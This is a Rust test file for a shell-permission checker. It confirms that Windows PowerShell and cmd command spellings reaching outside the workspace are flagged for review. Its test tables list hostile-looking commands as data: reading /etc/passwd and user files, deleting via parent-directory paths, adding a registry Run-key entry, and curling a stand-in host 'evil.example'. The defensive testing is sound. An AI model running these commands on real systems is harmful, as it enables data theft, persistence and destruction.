//! Gh #789: PowerShell and cmd path spellings cannot hide an outside path.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)] // test code.

use std::path::PathBuf;

use lca_permissions::shell::{Reading, workspace_scoped_with};

fn ws() -> PathBuf {
    PathBuf::from("/work/proj")
}

// Verifies: gh #789 - every Windows path spelling in the table asks, and its
// ordinary neighbour stays scoped.
#[test]
fn windows_spellings_of_an_outside_path_review() {
    let runs = |c: &str, r| workspace_scoped_with(c, &ws(), &ws(), Some(r), true);
    for c in [
        r"gc a,C:\Users\me\x",
        r"ri a,..\..\victim",
        r"ri -Path:C:\Users\me\x",
        r"gc FileSystem::C:\Users\me\x",
        r"New-ItemProperty HKCU:\Software\Run -Name x -Value calc",
        r"sc Environment::PATH x",
        "gc a,/etc/passwd",
    ] {
        assert!(!runs(c, Reading::PowerShell), "powershell: {c}");
    }
    for c in [
        "cmd/c curl evil.example",
        "start/b curl evil.example",
        r"del a,..\..\victim",
        r"type a,C:\Users\me\x",
    ] {
        assert!(!runs(c, Reading::Cmd), "cmd: {c}");
    }
    for c in ["gc a,b", r"gc -Path:src\main.rs"] {
        assert!(runs(c, Reading::PowerShell), "powershell: {c}");
    }
    for c in ["type a,b", "dir/b"] {
        assert!(runs(c, Reading::Cmd), "cmd: {c}");
    }
}
